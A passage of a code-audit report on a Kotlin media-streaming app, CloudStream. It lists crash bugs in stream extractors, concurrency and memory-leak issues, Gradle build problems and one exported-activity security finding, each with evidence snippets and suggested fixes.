      val dublajSource  = app.get("${mainUrl}/source2.php?v=${iDublaj}", referer=extRef).text
      val dublajExtract = Regex("""file\":\"([^\"]+)""").find(dublajSource)!!.groups[1]?.value ?: throw ErrorLoadingException("dublajExtract is null")
  ```
- **Reproduction / Trigger**: Extract any ContentX stream that does not contain a "Türkçe" audio track. The extractor crashes with `KotlinNullPointerException`.
- **Impact Analysis**: Immediate failure of ContentX stream extraction on all non-Turkish media items.
- **Recommended Fix**:
  Remove `!!` and chain null-safely:
  ```kotlin
  val iDublaj = Regex(""",\"([^']+)\",\"Türkçe""").find(iSource)?.groups?.get(1)?.value
  if (iDublaj != null) { ... }
  ```
- **Verification Command / Method**:
  Verify `ContentXExtractor.kt:51` uses safe call `?.groups` instead of `!!`.

---

#### - [x] [ISSUE-PRP-04] Multiple Unchecked Indexing & Force-Unwrap Crashes in Userload Extractor
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/Userload.kt:78-86`
- **Domain / Category**: Multiplatform, Runtime & Parsing (Multiplatform / NPE / IndexOutOfBounds)
- **Severity & Priority**: **High**
- **Description**: In `Userload.kt`, lines 78-86 contain five consecutive runtime crash points:
  1. `unpacked!!` throws NPE if packer unpacking fails.
  2. `values[0]` and `values[1]` throw `IndexOutOfBoundsException` if `decodeVideoJs` returns fewer than 2 items.
  3. `[0]` on `.filter { ... }` throws `IndexOutOfBoundsException` if no match occurs.
  4. `[1]` on `.split("=")` throws `IndexOutOfBoundsException` if the line lacks `=`.
  5. `selectFirst("title")!!` throws NPE if `<title>` tag is absent.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/Userload.kt:78-86
  val values = decodeVideoJs(videoJsToDecode)
  val morocco = unpacked!!.split(";").filter { it.contains(values[0]) }[0].split("=")[1].drop(1).dropLast(1)
  val mycountry = unpacked.split(";").filter { it.contains(values[1]) }[0].split("=")[1].drop(1).dropLast(1)
  ...
  val nameSource = app.get(url).document.head().selectFirst("title")!!.text()
  ```
- **Reproduction / Trigger**: Run Userload extraction on a modified or slightly updated landing page. The extractor throws `IndexOutOfBoundsException` or `NullPointerException`.
- **Impact Analysis**: Extreme brittleness and extractor failure upon minor DOM or script changes.
- **Recommended Fix**:
  Validate `unpacked`, use `firstOrNull()`, `getOrNull()`, and safe call chaining.
- **Verification Command / Method**:
  Verify `Userload.kt` does not use direct array indexing without size validation.

---

#### - [x] [ISSUE-PRP-06] Substring Mismatch & IndexOutOfBounds in VstreamhubHelper
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/helper/VstreamhubHelper.kt:27-31, 44-50`
- **Domain / Category**: Multiplatform, Runtime & Parsing (Multiplatform / Runtime)
- **Severity & Priority**: **High**
- **Description**: Line 27 tests `innerText.contains("file:")` (no space), but line 29 calls `innerText.indexOf("file: ")` (with space). If the JavaScript source contains `"file:"` without an immediate trailing space (or with a tab or newline), `indexOf()` returns `-1`. Passing `-1` to `substring(-1)` immediately throws `StringIndexOutOfBoundsException`. Additionally, `aa.indexOf("",")` returns `-1` if the string uses single quotes, throwing a second bounds exception.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/helper/VstreamhubHelper.kt:27-31
  if (innerText.contains("file:")) {
      val startString = "file: "
      val aa = innerText.substring(innerText.indexOf(startString))
      val linkUrl =
          aa.substring(startString.length + 1, aa.indexOf("",")).trim()
  ```
- **Reproduction / Trigger**: Extract streams from a provider using Vstreamhub where the packed script formats `file:"http..."` without a trailing space. The app throws `StringIndexOutOfBoundsException`.
- **Impact Analysis**: Failure of Vstreamhub stream extraction on formatting variations.
- **Recommended Fix**:
  Use regex pattern matching or check `indexOf >= 0`:
  ```kotlin
  val fileMatch = Regex("""file:\s*["']([^"']+)["']""").find(innerText)
  val linkUrl = fileMatch?.groupValues?.get(1) ?: return
  ```
- **Verification Command / Method**:
  Verify `VstreamhubHelper.kt` uses regex extraction instead of hardcoded substring index arithmetic.

---

#### - [x] [ISSUE-PRP-07] Unbounded Loop Counter & Unsupported Radix in JsHunter
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/JsHunter.kt:67-74`
- **Domain / Category**: Multiplatform, Runtime & Parsing (Multiplatform / Runtime)
- **Severity & Priority**: **High**
- **Description**: In `JsHunter.kt`:
  1. In the first while loop, if `n[e]` does not occur in `h` before the end of the string, `i` increments past `h.length`, crashing with `StringIndexOutOfBoundsException`.
  2. In the second while loop, `j.digitToChar()` defaults to radix 10 in Kotlin standard library. For standard Hunter obfuscations where `n.length` is 36 or 62 (alphanumeric alphabets), when `j >= 10`, `j.digitToChar()` immediately throws `IllegalArgumentException: Digit 10 out of bounds (0..9) for radix 10`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/JsHunter.kt:67-74
  while (h[i] != n[e]) {
      s += h[i]
      i++
  }
  while (j < n.length) {
      s = s.replace(n[j], j.digitToChar())
      j++
  }
  ```
- **Reproduction / Trigger**: Invoke `JsHunter.hunt()` on an obfuscated payload where the substitution alphabet has more than 10 characters. The method throws `IllegalArgumentException: Digit 10 out of bounds`.
- **Impact Analysis**: Complete breakdown of Hunter JavaScript deobfuscation for all alphabets with size > 10.
- **Recommended Fix**:
  Check `i < h.length` and specify radix 36 in `digitToChar`:
  ```kotlin
  while (i < h.length && h[i] != n[e]) {
      s += h[i]
      i++
  }
  while (j < n.length) {
      s = s.replace(n[j], j.digitToChar(36))
      j++
  }
  ```
- **Verification Command / Method**:
  Verify `JsHunter.kt:72` specifies `j.digitToChar(36)` and guards string bounds.

---

#### - [x] [ISSUE-PRP-09] Malformed Ciphertext Slice Crash in CryptoJSHelper
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/helper/CryptoJSHelper.kt:62-66`
- **Domain / Category**: Multiplatform, Runtime & Parsing (Multiplatform / Runtime)
- **Severity & Priority**: **High**
- **Description**: In `CryptoJSHelper.kt`, `decrypt()` base64-decodes the ciphertext and immediately slices the array with `copyOfRange(8, 16)` and `copyOfRange(16, ctBytes.size)`. If `cipherText` decodes to fewer than 16 bytes (e.g. empty string or truncated response), this throws `IllegalArgumentException: fromIndex(16) > toIndex(ctBytes.size)` or `IndexOutOfBoundsException`, aborting stream extraction.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/extractors/helper/CryptoJSHelper.kt:62-66
  fun decrypt(password: String, cipherText: String): String {
      val ctBytes = base64DecodeArray(cipherText)
      val saltBytes = ctBytes.copyOfRange(8, 16)
      val cipherTextBytes = ctBytes.copyOfRange(16, ctBytes.size)
  ```
- **Reproduction / Trigger**: Pass an empty string or invalid/truncated ciphertext to `CryptoJSHelper.decrypt()`. Slicing throws `IllegalArgumentException`.
- **Impact Analysis**: Crash in cryptographic helper on malformed server responses.
- **Recommended Fix**:
  Validate byte array length before slicing:
  ```kotlin
  fun decrypt(password: String, cipherText: String): String {
      val ctBytes = base64DecodeArray(cipherText)
      if (ctBytes.size < 16) return ""
      val saltBytes = ctBytes.copyOfRange(8, 16)
      val cipherTextBytes = ctBytes.copyOfRange(16, ctBytes.size)
  ```
- **Verification Command / Method**:
  Verify `CryptoJSHelper.kt:62` validates `ctBytes.size >= 16`.

---

#### - [x] [ISSUE-PRP-11] Unchecked Collection `first` Throws NoSuchElementException in CrossTmdbProvider
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/metaproviders/CrossTmdbProvider.kt:85-98`
- **Domain / Category**: Multiplatform, Runtime & Parsing (Multiplatform / Runtime)
- **Severity & Priority**: **High**
- **Description**: In `CrossTmdbProvider.kt`, `api.search(this.name)?.first { ... }` is used instead of `firstOrNull { ... }`. If the search results returned by `api` do not match the predicate (e.g. differing title or release year mismatch), `first` throws `NoSuchElementException`, terminating the parallel coroutine in `validApis.amap` and failing the load request.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/metaproviders/CrossTmdbProvider.kt:85-98
  return@amap api.search(this.name)?.first {
      if (filterName(it.name).equals(
              matchName,
              ignoreCase = true
          )
      ) {
          if (it is MovieSearchResponse)
              if (it.year != null && this.year != null && it.year != this.year)
                  return@first false

          return@first true
      }
      false
  }?.let { search ->
  ```
- **Reproduction / Trigger**: Search for media where CrossTmdb matches a title with an unmatched release year. The call throws `NoSuchElementException`.
- **Impact Analysis**: Failure to resolve metadata and stream links for valid search queries.
- **Recommended Fix**:
  Replace `first` with `firstOrNull`:
  ```kotlin
  return@amap api.search(this.name)?.firstOrNull { ... }?.let { search ->
  ```
- **Verification Command / Method**:
  Verify `CrossTmdbProvider.kt:87` uses `firstOrNull` instead of `first`.

---

#### - [x] [ISSUE-PRP-13] Broken URL Extraction Logic in SyncRedirector
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/metaproviders/SyncRedirector.kt:44-50`
- **Domain / Category**: Multiplatform, Runtime & Parsing (Multiplatform / Parsing)
- **Severity & Priority**: **High**
- **Description**: `syncIds` defines regexes with capture groups for IDs, e.g. `Regex("""myanimelist\.net/anime/(\d+)""")`. Line 46 uses `.value` (which returns the entire match, e.g. `myanimelist.net/anime/12345`) instead of `groupValues[1]` (which is `12345`). Passing `myanimelist.net/anime/12345` into `providerApi.getLoadUrl(syncName, it)` corrupts the lookup URL (e.g. `https://provider.com/watch/myanimelist.net/anime/12345`), causing 404 errors.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/metaproviders/SyncRedirector.kt:44-50
  return syncIds.firstNotNullOfOrNull { (syncName, syncRegex) ->
      if (providerApi.supportedSyncNames.contains(syncName)) {
          syncRegex.find(url)?.value?.let {
              safeAsync {
                  providerApi.getLoadUrl(syncName, it)
              }
          }
      } else null
  } ?: url
  ```
- **Reproduction / Trigger**: Attempt to resolve a MAL or AniList sync redirect URL. The target provider receives a malformed ID string containing the entire domain path, returning HTTP 404.
- **Impact Analysis**: Complete failure of sync redirection from external tracking links to provider watch pages.
- **Recommended Fix**:
  Extract capture group 1:
  ```kotlin
  val id = syncRegex.find(url)?.groupValues?.getOrNull(1)
  if (id != null) {
      safeAsync { providerApi.getLoadUrl(syncName, id) }
  } else null
  ```
- **Verification Command / Method**:
  Verify `SyncRedirector.kt:46` accesses `groupValues[1]`.

---

#### - [ ] [ISSUE-CON-02] Background Download Detachment During Plugin Update Cancellation
- **File Path & Line Number(s)**: `shared/src/commonMain/kotlin/com/lagradost/cloudstream4/viewmodels/ExtensionsViewModel2.kt:512-520, 907-913`
- **Domain / Category**: Shared Concurrency & State Management (Concurrency / Resource Leak)
- **Severity & Priority**: **High**
- **Description**: When a user cancels the "Update All Plugins" dialog, `CancelPluginsUpdate` merely updates the UI state (`copy(updateAllPluginsDialog = null)`). It never halts or cancels the active plugin downloads launched onto `downloadDispatcher`. The downloads continue running in the background, consuming mobile data, writing files to disk, and installing plugins against the user's explicit intent to cancel.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // shared/src/commonMain/kotlin/com/lagradost/cloudstream4/viewmodels/ExtensionsViewModel2.kt:512-520, 907-913
  ExtensionsAction.CancelPluginsUpdate -> {
      viewModelScope.launch {
          updatePluginsDispatcher.launch {
              updateState {
                  copy(updateAllPluginsDialog = null)
              }
          }
      }
  }

  for (plugin in plugins) {
      downloadDispatcher.launch(plugin.uuid) {
          val isSuccess = downloadPlugin(plugin)
  ```
- **Reproduction / Trigger**: Click "Update All Plugins". Immediately click "Cancel". Inspect network activity: background plugin downloads continue to completion and install onto the device.
- **Impact Analysis**: Unwanted background network consumption and plugin modifications following user cancellation.
- **Recommended Fix**:
  Iterate over active plugin downloads and cancel them upon receiving `CancelPluginsUpdate`:
  ```kotlin
  ExtensionsAction.CancelPluginsUpdate -> {
      viewModelScope.launch {
          updatePluginsDispatcher.launch {
              for (plugin in plugins) {
                  downloadDispatcher.cancel(plugin.uuid)
              }
              updateState { copy(updateAllPluginsDialog = null) }
          }
      }
  }
  ```
- **Verification Command / Method**:
  Verify `CancelPluginsUpdate` in `ExtensionsViewModel2.kt` cancels active jobs in `downloadDispatcher`.

---

#### - [x] [ISSUE-CON-03] Thread-Unsafe Singleton Cache in `MainAPI`
- **File Path & Line Number(s)**: `library/src/commonMain/kotlin/com/lagradost/cloudstream3/MainAPI.kt:245, 273-277`
- **Domain / Category**: Shared Concurrency & State Management (Concurrency)
- **Severity & Priority**: **High**
- **Description**: `MainAPI` instances are long-lived singletons shared across multiple worker threads. `trackerCache` is declared as a plain `private var trackerCache: HashMap<String, AniSearch> = hashMapOf()` and mutated without synchronization. Under concurrent search or batch loading, concurrent writes to `HashMap` corrupt table bucket linked lists, causing `ConcurrentModificationException` or infinite loops in JVM hash bucket resolution.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // library/src/commonMain/kotlin/com/lagradost/cloudstream3/MainAPI.kt:245, 273-277
  private var trackerCache: HashMap<String, AniSearch> = hashMapOf()

  val search =
      trackerCache[mainTitle]
          ?: searchAnilist(mainTitle)?.also {
              trackerCache[mainTitle] = it
          } ?: return null
  ```
- **Reproduction / Trigger**: Perform multi-provider searches across 10+ providers simultaneously. Observe intermittent `ConcurrentModificationException` in `trackerCache`.
- **Impact Analysis**: Concurrency crashes and risk of 100% CPU lockup in unsynchronized `HashMap.get()` bucket traversal.
- **Recommended Fix**:
  Use `ConcurrentHashMap` on JVM or a thread-safe synchronized cache wrapper:
  ```kotlin
  private val trackerCache = io.ktor.util.collections.ConcurrentMap<String, AniSearch>()
  ```
- **Verification Command / Method**:
  Verify `trackerCache` in `MainAPI.kt` is a thread-safe map implementation.

---

#### - [x] [ISSUE-CON-04] Unsynchronized Iteration on `AtomicList` / `AtomicMutableList`
- **File Path & Line Number(s)**:
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/AtomicList.kt:30, 55`
  - `library/src/commonMain/kotlin/com/lagradost/cloudstream3/utils/ExtractorApi.kt:1348`
- **Domain / Category**: Shared Concurrency & State Management (Concurrency)
- **Severity & Priority**: **High**
- **Description**: `AtomicList` explicitly leaves its iterator unsynchronized, requiring callers to synchronize externally (`// Iterators intentionally NOT synchronized, callers must use withLock { } for safe iteration`). However, `ExtractorApi.kt:1348` iterates over `extractorApis` in a plain `for (api in extractorApis)` loop without holding any lock. When an extension registers an extractor via `extractorApis.add(...)` during video loading, this throws `ConcurrentModificationException`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // AtomicList.kt:30, 55
  override fun iterator(): MutableIterator<T> = mutableDelegate.iterator()

  // ExtractorApi.kt:1348
  for (api in extractorApis) {
  ```
- **Reproduction / Trigger**: Concurrently register an extractor while resolving a video link that iterates `extractorApis`. The loop throws `ConcurrentModificationException`.
- **Impact Analysis**: Unstable extractor resolution and playback failure during concurrent plugin initialization.
- **Recommended Fix**:
  Create a defensive snapshot copy before iterating:
  ```kotlin
  for (api in extractorApis.toList()) { ... }
  ```
- **Verification Command / Method**:
  Verify `ExtractorApi.kt:1348` iterates on `extractorApis.toList()`.

---

#### - [ ] [ISSUE-BLD-11] Configuration Cache Invalidation via Wall-Clock Timestamps
- **File Path & Line Number(s)**: `app/build.gradle.kts:120, 179`
- **Domain / Category**: Build Systems, CI/CD & Tooling (Gradle)
- **Severity & Priority**: **High**
- **Description**: In `app/build.gradle.kts`, `buildConfigField("long", "BUILD_DATE", "${System.currentTimeMillis()}")` and `versionCode = (System.currentTimeMillis() / 60000).toInt()` are evaluated directly in the project configuration phase. Because `gradle.properties` sets `org.gradle.configuration-cache=true`, every build invocation produces a different timestamp, completely invalidating Gradle's configuration cache and forcing expensive re-evaluations on every compile.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // app/build.gradle.kts:120, 179
  buildConfigField(
      "long",
      "BUILD_DATE",
      "${System.currentTimeMillis()}"
  )
  ...
  versionCode = (System.currentTimeMillis() / 60000).toInt()
  ```
- **Reproduction / Trigger**: Run `./gradlew compileStableDebugKotlin --configuration-cache` twice. Gradle reports: `Calculating task graph as configuration cache cannot be reused because an input has changed`.
- **Impact Analysis**: 100% configuration cache miss rate, adding 15-45 seconds of configuration overhead to every local and CI build invocation.
- **Recommended Fix**:
  Use Gradle `ValueSource` providers or commit Git timestamps that remain stable across identical sources:
  ```kotlin
  val buildDateProvider = providers.provider { System.currentTimeMillis() }
  ```
- **Verification Command / Method**:
  Run `./gradlew help --configuration-cache` twice and verify configuration cache is successfully reused.


---

### Section 3.3: Medium Severity Issues


#### - [ ] [ISSUE-BLD-05] `makeJar` / `copyJar` Task Fragility & Lifecycle Pollution
- **Exact File Path & Line Number(s)**: `app/build.gradle.kts:306-329`, `.github/workflows/prerelease.yml:58,79`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **Medium**
- **Description**: In `app/build.gradle.kts`, `copyJar` declares `dependsOn("build", ":library:jvmJar")`. Calling the generic `"build"` task triggers all 4 build variants and runs full unit tests and Android Lint, exacerbating the JVM Metaspace issue (ISSUE-BLD-01). Furthermore, `copyJar` hardcodes paths to `prereleaseDebug` classes, but `prerelease.yml` runs `assemblePrereleaseRelease` and `makeJar`, packaging debug classes into release distributions.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // app/build.gradle.kts:306-329
  tasks.register<Copy>("copyJar") {
      dependsOn("build", ":library:jvmJar")
      from("build/intermediates/compile_app_classes_jar/prereleaseDebug/bundlePrereleaseDebugClassesToCompileJar", ...)
      into("build/app-classes")
  }
  ```
- **Reproduction / Trigger**: Run `.\gradlew.bat makeJar`.
- **Impact Analysis**: Unreliable, slow build packaging with mismatched variant bytecodes in release JARs.
- **Recommended Fix**:
  Decouple `copyJar` from `"build"` and connect it directly to the specific compilation task output provider (e.g. `bundlePrereleaseReleaseClassesToCompileJar`).
- **Verification Command / Method**:
  Inspect `app/build.gradle.kts:306` to confirm dependency on specific task providers rather than `"build"`.

---

#### - [ ] [ISSUE-BLD-06] Skiko Version Incompatibility in Desktop and Shared Modules
- **Exact File Path & Line Number(s)**:
  - `gradle/libs.versions.toml:11, 59`
  - `desktopApp/build.gradle.kts:17-20`
  - `shared/build.gradle.kts:36-37`
- **Domain / Category**: Build, Test, Lint & Tooling
- **Severity & Priority**: **Medium**
- **Description**: `libs.versions.toml` pins Coil to `3.3.0` which depends on `skiko:0.9.4.2`, while Compose Multiplatform `1.12.0` requires `skiko:0.150.1`. Gradle emits compatibility warnings during desktop compilation.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```
  w: Skiko dependencies' versions are incompatible.
      io.coil-kt.coil3:coil-core-jvm:3.3.0
      \--- org.jetbrains.skiko:skiko:0.9.4.2 -> 0.150.1
  This may lead to compilation errors or unexpected behavior at runtime.
  ```
- **Reproduction / Trigger**: Run `.\gradlew.bat desktopApp:compileKotlinJvm`.
- **Impact Analysis**: Potential native graphics crashes and link errors on desktop platforms.
- **Recommended Fix**:
  Enforce a dependency constraint in `desktopApp/build.gradle.kts` aligning Skiko to `0.150.1`.
- **Verification Command / Method**:
  Run `.\gradlew.bat desktopApp:compileKotlinJvm` and verify no Skiko incompatibility warnings appear.

---

#### - [ ] [ISSUE-COR-15] Static ActivityResultLauncher in BackupUtils Leaks FragmentActivity
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/BackupUtils.kt:260-264`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: `BackupUtils.kt` holds a private top-level variable `private var restoreFileSelector: ActivityResultLauncher<Array<String>>? = null`. When `FragmentActivity.setUpBackup()` is called, it assigns the launcher to this static variable without ever clearing it on activity destroy.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // BackupUtils.kt:260-264
  private var restoreFileSelector: ActivityResultLauncher<Array<String>>? = null
  fun FragmentActivity.setUpBackup() {
      restoreFileSelector = registerForActivityResult(...)
  ```
- **Reproduction / Trigger**: Open Settings -> Backup & Restore, rotate the screen or press back.
- **Impact Analysis**: Permanent leak of the `FragmentActivity` context and all its attached views.
- **Recommended Fix**:
  Move the launcher into the Fragment/Activity lifecycle or provide a cleanup function to set `restoreFileSelector = null` in `onDestroy`.
- **Verification Command / Method**:
  Inspect `BackupUtils.kt:260` to ensure static launcher references are properly lifecycle-managed.

---

#### - [ ] [ISSUE-COR-16] Main-Thread Recursive Directory Deletion on CronetEngine Initialization
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/player/CS3IPlayer.kt:787-791, 2026`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: In `CS3IPlayer.kt`, initializing `CronetEngine` synchronously executes `cacheDirectory.deleteRecursively()` on the Android main thread. If the Cronet cache contains hundreds of files, this synchronous disk I/O causes UI frame drops and ANR (Application Not Responding) warnings.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // CS3IPlayer.kt:787-791
  val cacheDirectory = File(context.cacheDir, "CronetEngine")
  cacheDirectory.deleteRecursively() // DISK I/O ON MAIN THREAD!
  if (!cacheDirectory.exists()) {
      cacheDirectory.mkdirs()
  }
  ```
- **Reproduction / Trigger**: Start video playback after accumulated Cronet cache usage.
- **Impact Analysis**: UI stutter, dropped frames, and potential main thread ANR crashes.
- **Recommended Fix**:
  Offload Cronet cache maintenance to `Dispatchers.IO`:
  ```kotlin
  withContext(Dispatchers.IO) {
      val cacheDirectory = File(context.cacheDir, "CronetEngine")
      cacheDirectory.deleteRecursively()
      cacheDirectory.mkdirs()
  }
  ```
- **Verification Command / Method**:
  Verify `deleteRecursively()` in `CS3IPlayer.kt:788` is dispatched off the main thread.

---

#### - [ ] [ISSUE-COR-17] DynamicRangeCompressor Calculates pow() and ln() Per Sample in Audio Hot Path
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/player/DynamicRangeCompressor.kt:166-175, 178-194, 263-266`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: `DynamicRangeCompressor` processes audio samples in real time. Inside the per-sample inner loop, it repeatedly invokes `dbToLinear` and `linearToDb`, executing transcendental operations (`10f.pow(...)` and `ln(...)`) up to 48,000 times per second per channel.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DynamicRangeCompressor.kt:166-175
  private fun dbToLinear(db: Float): Float = 10f.pow(db / 20f)
  private fun linearToDb(linear: Float): Float =
      if (linear <= 0f) -120f else (20.0 * ln(linear.toDouble()) / ln(10.0)).toFloat()
  ```
- **Reproduction / Trigger**: Enable Dynamic Range Compression during video playback.
- **Impact Analysis**: High CPU consumption, audio stutter/crackling on lower-end hardware, and battery drain.
- **Recommended Fix**:
  Precalculate a lookup table (LUT) or use a fast polynomial approximation for dB-to-linear conversions.
- **Verification Command / Method**:
  Inspect `DynamicRangeCompressor.kt:166` to verify LUT or fast math optimizations.

---

#### - [ ] [ISSUE-COR-18] SharedPreferences Shallow Clone of Entire Map on getKeys()
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/utils/DataStore.kt:125-129`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: In `DataStore.kt`, `Context.getKeys(folder: String)` calls `getSharedPrefs().all.keys`. In Android, `SharedPreferences.getAll()` creates a complete shallow copy of the entire preference HashMap on every call, allocating thousands of string objects during frequent lookups.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DataStore.kt:125-129
  fun Context.getKeys(folder: String): List<String> {
      val fixedFolder = folder.trimEnd('/') + "/"
      return this.getSharedPrefs().all.keys.filter { it.startsWith(fixedFolder) }
  }
  ```
- **Reproduction / Trigger**: Perform bulk downloads or query watch history with a large database.
- **Impact Analysis**: Memory churn, frequent GC pauses, and degraded responsiveness.
- **Recommended Fix**:
  Maintain a separate in-memory `Set<String>` index of active keys, or cache the key list with cache invalidation on write.
- **Verification Command / Method**:
  Inspect `DataStore.kt:125` to verify key indexing optimization.

---

#### - [ ] [ISSUE-COR-19] Subtitle Parser Recompiles Regex on Every Subtitle Line Tag
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/player/CustomSubripParser.kt:124, 258`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: In `CustomSubripParser.kt`, `tag.matches(SUBRIP_ALIGNMENT_TAG.toRegex())` compiles a new `Regex` object on every parsed HTML-like tag in every subtitle cue.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // CustomSubripParser.kt:124, 258
  private const val SUBRIP_ALIGNMENT_TAG = "\\{\\\\an[1-9]\\}"
  ...
  if (tag.matches(SUBRIP_ALIGNMENT_TAG.toRegex()))
  ```
- **Reproduction / Trigger**: Play media with dense SubRip (.srt) subtitles containing formatting tags.
- **Impact Analysis**: Unnecessary object allocations and CPU cycles spent compiling regular expressions in media playback loops.
- **Recommended Fix**:
  Precompile the regex once as a top-level or companion constant:
  ```kotlin
  private val SUBRIP_ALIGNMENT_REGEX = Regex("\\{\\\\an[1-9]\\}")
  ...
  if (SUBRIP_ALIGNMENT_REGEX.matches(tag))
  ```
- **Verification Command / Method**:
  Inspect `CustomSubripParser.kt:124, 258` to verify regex precompilation.

---

#### - [ ] [ISSUE-COR-20] DdosGuardKiller Leaks 403 Response Body Before Bypass Call
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/network/DdosGuardKiller.kt:28-31`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: In `DdosGuardKiller.kt`, when a 403 status code is encountered, the interceptor calls `bypassDdosGuard(request)` without closing the initial 403 HTTP `response`.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DdosGuardKiller.kt:28-31
  val response = chain.proceed(request)
  return@runBlocking if (response.code == 403) {
      bypassDdosGuard(request) // response is never closed!
  } else response
  ```
- **Reproduction / Trigger**: Scrape websites protected by DDoS-Guard.
- **Impact Analysis**: Leaks OkHttp socket connections and response body buffers, leading to connection pool exhaustion.
- **Recommended Fix**:
  Close the initial response before attempting the bypass:
  ```kotlin
  if (response.code == 403) {
      response.close()
      bypassDdosGuard(request)
  } else response
  ```
- **Verification Command / Method**:
  Verify `response.close()` is called in `DdosGuardKiller.kt:29`.

---

#### - [ ] [ISSUE-COR-21] DownloaderTestImpl Leaks OkHttp Response on Read Failure
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/DownloaderTestImpl.kt:38-49`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: `DownloaderTestImpl.kt` executes `client.newCall(...).execute()` and accesses `response.body.string()` without a `use` block or try-finally closure. If reading the body throws an `IOException`, the response stream is never closed.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // DownloaderTestImpl.kt:38-49
  val response = client.newCall(requestBuilder.build()).execute()
  val body = response.body
  val responseBodyToReturn: String = body.string()
  ```
- **Reproduction / Trigger**: Execute download tests with interrupted or faulty network connections.
- **Impact Analysis**: Leaked socket descriptors and lingering HTTP connections.
- **Recommended Fix**:
  Enclose response consumption in `response.use { ... }`:
  ```kotlin
  client.newCall(requestBuilder.build()).execute().use { response ->
      return response.body?.string() ?: ""
  }
  ```
- **Verification Command / Method**:
  Inspect `DownloaderTestImpl.kt:38-49` to ensure `use` block is applied.

---

#### - [ ] [ISSUE-COR-22] BaseAdapter Static layoutManagerStates Map Leaks View States Permanently
- **Exact File Path & Line Number(s)**: `app/src/main/java/com/lagradost/cloudstream3/ui/BaseAdapter.kt:188-195, 303`
- **Domain / Category**: Core Logic, Concurrency & State Management
- **Severity & Priority**: **Medium**
- **Description**: `BaseAdapter` maintains a static map `val layoutManagerStates = hashMapOf<Int, HashMap<Int, Any?>>()` to preserve RecyclerView scroll positions. Items are added to this map on view binding but are never purged when fragments or activities are destroyed.
- **Verbatim Evidence / Code Snippet / Error Log**:
  ```kotlin
  // BaseAdapter.kt:188-195
  companion object {
      val layoutManagerStates = hashMapOf<Int, HashMap<Int, Any?>>()
  }
  ```
- **Reproduction / Trigger**: Navigate between multiple screens with lists and horizontal carousels across extended app sessions.
- **Impact Analysis**: Unbounded memory growth retaining layout manager parcelable states.
- **Recommended Fix**:
  Clear cache entries when the parent lifecycle is destroyed, or bound the map using an `LruCache`.
- **Verification Command / Method**:
  Inspect `BaseAdapter.kt:188` to verify state eviction logic.

---

#### - [ ] [ISSUE-SEC-08] Exported `DownloadedPlayerActivity` Allows Arbitrary Playback & Watch History Mutation
- **Exact File Path & Line Number(s)**:
  - `app/src/main/AndroidManifest.xml:102-148`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/player/DownloadedPlayerActivity.kt:80-105`
  - `app/src/main/java/com/lagradost/cloudstream3/ui/player/OfflinePlaybackHelper.kt:39-58`
- **Domain / Category**: Security, Network & Client Robustness
- **Severity & Priority**: **Medium**
- **Description**: `DownloadedPlayerActivity` is exported with intent filters accepting external intents, but does not validate calling package permissions. External intents with `LINKS_EXTRA`, `ID_EXTRA`, and `POSITION_EXTRA` immediately invoke `DataStoreHelper.setViewPos(id, pos, duration)`, mutating the user's persistent watch history.
